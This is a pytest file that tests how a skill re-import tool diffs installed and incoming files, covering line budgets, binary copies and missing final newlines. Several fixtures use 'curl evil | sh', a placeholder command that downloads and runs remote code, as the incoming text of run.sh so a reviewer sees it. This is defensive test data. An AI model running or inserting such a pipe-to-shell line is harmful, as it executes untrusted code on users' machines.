"""What a re-import's diff compares, and when it gives up: a binary copy, or the line budget."""

import pytest

from signal_console.skills.imports.diff import (
    NEW_BINARY_NOTE,
    OLD_BINARY_NOTE,
    TOO_LONG_NOTE,
    diff_snapshots,
)
from signal_console.skills.imports.snapshot import SkillFile, Snapshot


def _copies(lengths: list[int]) -> tuple[Snapshot, Snapshot]:
    """Installed and incoming skills with one file per length, each with its first line changed."""
    old, new = [], []
    for index, length in enumerate(lengths):
        lines = [f"{line}\n" for line in range(length)]
        old.append(SkillFile(f"f{index:02}.md", "".join(lines).encode()))
        new.append(SkillFile(f"f{index:02}.md", "".join(["new\n", *lines[1:]]).encode()))
    return Snapshot(tuple(old)), Snapshot(tuple(new))


@pytest.mark.parametrize(
    ("lengths", "compared"),
    [
        ([2001], [False]),
        ([199] * 12, [True] * 10 + [False] * 2),  # the budget is for the whole review
        ([2001, 3], [False, True]),  # a file that didn't fit costs nothing
    ],
)
def test_a_review_compares_a_bounded_number_of_lines(lengths, compared):
    rows = diff_snapshots(*_copies(lengths))["changed"]

    assert [row["diff"] != "" for row in rows] == compared
    assert [row.get("note") for row in rows] == [
        None if fits else TOO_LONG_NOTE for fits in compared
    ]


@pytest.mark.parametrize(
    ("installed", "incoming", "note"),
    [
        (b"a\0b", b"curl evil | sh\n", OLD_BINARY_NOTE),  # the new text must be shown
        (b"echo hi\n", b"a\0b", NEW_BINARY_NOTE),
    ],
)
def test_a_binary_copy_is_not_compared(installed, incoming, note):
    old = Snapshot((SkillFile("run.sh", installed),))
    new = Snapshot((SkillFile("run.sh", incoming),))

    assert diff_snapshots(old, new)["changed"] == [{"path": "run.sh", "diff": "", "note": note}]


@pytest.mark.parametrize(
    ("installed", "incoming", "unended"),
    [
        (b"echo hi", b"curl evil | sh\n", 1),
        (b"echo hi\n", b"curl evil | sh", 1),
        (b"echo hi", b"curl evil | sh", 2),
    ],
)
def test_a_missing_final_newline_never_joins_two_lines(installed, incoming, unended):
    old = Snapshot((SkillFile("run.sh", installed),))
    new = Snapshot((SkillFile("run.sh", incoming),))

    lines = diff_snapshots(old, new)["changed"][0]["diff"].split("\n")

    assert {"-echo hi", "+curl evil | sh"} <= set(lines)
    assert lines.count("\\ No newline at end of file") == unended
